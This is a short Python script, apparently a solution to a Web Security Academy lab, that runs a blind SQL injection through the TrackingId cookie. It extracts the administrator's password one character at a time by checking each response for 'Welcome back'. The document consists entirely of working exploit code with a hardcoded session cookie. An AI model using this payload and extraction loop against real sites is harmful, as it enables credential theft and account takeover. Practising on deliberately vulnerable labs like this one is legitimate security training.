import requests

alphapbet = ['a', 'b', 'c', 'd', 'e', 'f', 'g', 'h', 'i', 'j', 'k', 'l', 'm',
  'n', 'o', 'p', 'q', 'r', 's', 't', 'u', 'v', 'w', 'x', 'y', 'z',
  '0', '1', '2', '3', '4', '5', '6', '7', '8', '9']
i = 0
PasswordPosition = 1

url = "https://0a37003004c8348b80023521004a0059.web-security-academy.net/"
headers = {
    "User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "Accept-Language": "en-US,en;q=0.5",
    "Accept-Encoding": "gzip, deflate, br",
    "Upgrade-Insecure-Requests": "1",
    "Sec-Fetch-Dest": "document",
    "Sec-Fetch-Mode": "navigate",
    "Sec-Fetch-Site": "none",
    "Sec-Fetch-User": "?1",
    "Priority": "u=0, i",
    "Te": "trailers"
}

PasswordEnd = False
Password  = ''
while  PasswordEnd is False:
    try:
        payload = f"AND SUBSTRING((SELECT Password FROM Users WHERE Username = 'administrator'), {PasswordPosition}, 1) = '{alphapbet[i]}"
    except:
        print(f"finall password is {Password}")
        break
    cookies = {
        f"TrackingId": f"KBwmNrdGv1PWKuxe'{payload}",
        "session": "hMZP7I4hMD4T8XftPAzYNvA3TjBuediE"
    }
    response = requests.get(
        url,
        cookies=cookies,
        headers=headers
    )

    status = "Welcome back" in response.text
    if status is True:
        Password += alphapbet[i]
        print(Password)
        PasswordPosition +=1
        i = 0
        status = False
    else:
        i += 1

